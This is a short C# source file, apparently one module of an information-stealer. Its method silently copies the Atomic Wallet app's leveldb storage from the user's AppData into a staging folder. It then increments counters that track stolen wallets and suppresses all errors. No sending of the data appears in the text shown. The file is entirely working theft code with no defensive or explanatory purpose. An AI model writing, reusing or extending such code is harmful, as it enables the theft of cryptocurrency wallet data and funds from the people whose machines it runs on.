using System;
using System.IO;

namespace SHARP
{
    class AtomicWallet
    {
        public static string AtomDir = "\\Wallets\\Atomic\\Local Storage\\leveldb\\";
        public static void AtomicStr(string directorypath)  // Works
        {
            try
            {
                foreach (FileInfo file in new DirectoryInfo(Help.AppData + "\\atomic\\Local Storage\\leveldb\\").GetFiles())
                {
                    Directory.CreateDirectory(directorypath + AtomDir);
                    file.CopyTo(directorypath + AtomDir + file.Name);
                }
                Counting.atomicwallet++;
                Counting.Wallets++;
            }
            catch
            {
                return;   
            }

        }
    }
}
